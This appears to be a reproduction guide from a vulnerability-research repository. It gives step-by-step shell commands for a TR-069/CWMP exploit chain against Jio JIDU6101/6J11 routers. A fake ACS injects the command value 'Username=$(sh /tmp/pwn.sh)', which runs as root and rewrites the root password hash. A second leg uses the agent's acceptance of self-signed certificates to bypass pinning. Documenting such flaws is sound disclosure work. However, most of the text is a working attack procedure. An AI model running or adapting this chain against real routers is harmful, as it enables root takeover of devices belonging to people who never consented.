# Reproduction procedure

> [!WARNING]
> **Authorized bench use only** — hardware you own outright, never
> ISP-leased CPE, never a production ACS. See the repository README.

> [!NOTE]
> **About the orchestrator:** the one-command orchestrator that drove the
> live proof (`deliver_chain.py`) is deliberately **not published** with
> this repository. Everything it does is documented below and in
> `../docs/CHAIN.md` §1, and every component it used **is** published
> (`fake_acs.py`, `listen9999.lua`, `staged_payload.sh`). The chain itself
> — the part that matters — is fully reproducible from this repository
> over an authorized bench root channel.

## Prerequisites

- A Jio JIDU6101 **or** JIDU6J11 you own, on your bench, reachable from
  the PC on the LAN (`192.168.31.1` by default). This procedure is the
  PC-hosted delivery variant, live-proven on the 6J01 (`../evidence/`);
  the 6J11-proven on-device variant is in
  `../analysis/04-bench-arming-reproduction.md` — the CWMP session
  served is the same for both lineups.
- An **authorized bench root channel** to the unit (SSH as root) — used
  only to stage the lab environment.
- Python 3.10+ with `cryptography` (`pip install cryptography`) — the ACS
  script has no other dependencies.
- The PC must be able to listen on TCP 8443 for the device, and reach the
  device on TCP 22. Verify before starting: from the unit's shell,
  `echo | openssl s_client -connect <PC_IP>:8443`.

## Procedure

### 1. Stage the lab environment (over the bench root channel)

Run on the device (see `../docs/CHAIN.md` §1 for the full annotated list):

```sh
date -s @<epoch>                                        # clock: TLS validity window
cp /etc/acs_middle_certs_pub_pinning.pem /tmp/pinning.pristine

# install the lab pin bundle: leaf PEM, then CA PEM, each preceded by
# its "openssl x509 -noout -subject -issuer" headers, concatenated into
# /etc/acs_middle_certs_pub_pinning.pem

uci add_list dhcp.@dnsmasq[0].address='/acs.oss.jio.com/<BENCH_PC_IP>'
uci set tr069.@acs[0].interface='br-lan'
uci commit dhcp; uci commit tr069; /etc/init.d/dnsmasq restart

ubus call service delete '{"name":"tr069"}'
killall -9 cwmpc lua
rm -f /etc/keep/cpestate.xml /etc/keep/config.save      # bootstrap profile

# transfer listener (arm leg)
cp listen9999.lua /tmp/listen9999.lua
( lua /tmp/listen9999.lua >/tmp/listen9999.out 2>&1 & )

# staged payload (edit ROOT_PW in staged_payload.sh first)
cp staged_payload.sh /tmp/pwn.sh && chmod 700 /tmp/pwn.sh
```

### 2. Run the fake ACS on the bench PC

The lab CA+leaf you installed in the pin bundle must be the certificate
the ACS serves — generate the same pair on the PC (the leaf signed by the
lab CA; see `fake_acs.py`'s certificate builders) and:

```sh
python fake_acs.py arm --port 8443 \
    --download-url http://192.168.31.1:9999/f.img
# SPV value defaults to "$(sh /tmp/pwn.sh)" - keep it SHORT (findings/01)
```

### 3. Start the agent

```sh
rm -f /tmp/jioCwmpcLog
( /sbin/cwmpc -d -v >>/tmp/cwmpc.log 2>&1 & )
```

The bootstrap Inform lands on the fake ACS within minutes. The ACS
answers POST-by-POST (`evidence/6j01/01` and `evidence/6j11/01`): `InformResponse` →
`SetParameterValues(Username=$(sh /tmp/pwn.sh))` → `Download` → `204`.
The Username substitution executes as root (password + marker) and the
Download arms the kill-switch in-session.

### 4. Verify

```sh
ssh root@192.168.31.1        # the password staged_payload.sh chose
> id                         # uid=0(root)
> ls -la /tmp/TR069_ONLY_VIA_CWMP
> grep ^root: /etc/shadow    # hash written by the payload
```

Attribution is unambiguous when the bench bootstrap password **stops
working** after the delivery — the only writer of the new hash is the
CWMP payload.

### 5. Restore stock config

```sh
killall -9 cwmpc lua
uci del_list dhcp.@dnsmasq[0].address='/acs.oss.jio.com/<BENCH_PC_IP>'
uci set tr069.@acs[0].interface=''
uci commit dhcp; uci commit tr069; /etc/init.d/dnsmasq restart
cp /tmp/pinning.pristine /etc/acs_middle_certs_pub_pinning.pem
rm -f /etc/keep/cpestate.xml /etc/keep/config.save
/etc/init.d/tr069 start
```

## The pristine-pinning leg (kill-switch bypass)

With the pristine factory pin bundle in place and the agent armed (the
pending `Download` re-arms at every agent start — `../evidence/04`):

```sh
python fake_acs.py exploit --port 8443
```

The agent accepts the **self-signed** certificate
(`verifyStatus = 18 → proto_CheckCertificate(): skipping CA check`).

## Read this before blaming the chain

The seven session requirements in `../findings/` are **not optional**.
The four that fail silently:

1. long `Username` values (keep the value ≤ ~16 chars — stage the payload,
   invoke with `$(sh /tmp/pwn.sh)`);
2. pipelined responses (answer POST-by-POST, one response each);
3. missing kRSA suites (`ALL:@SECLEVEL=0` — already set in `fake_acs.py`);
4. registered session profile (deliver in the bootstrap profile — the
   staging above wipes the CWMP state for you).

If the delivery stalls, on the device:

```sh
grep -E 'xfrConnected|skipping CA|verifyStatus|Post to ACS|setManagementServer' \
  /tmp/jioCwmpcLog | tail -10
```

and on the PC, the fake ACS console (it prints every request/response).
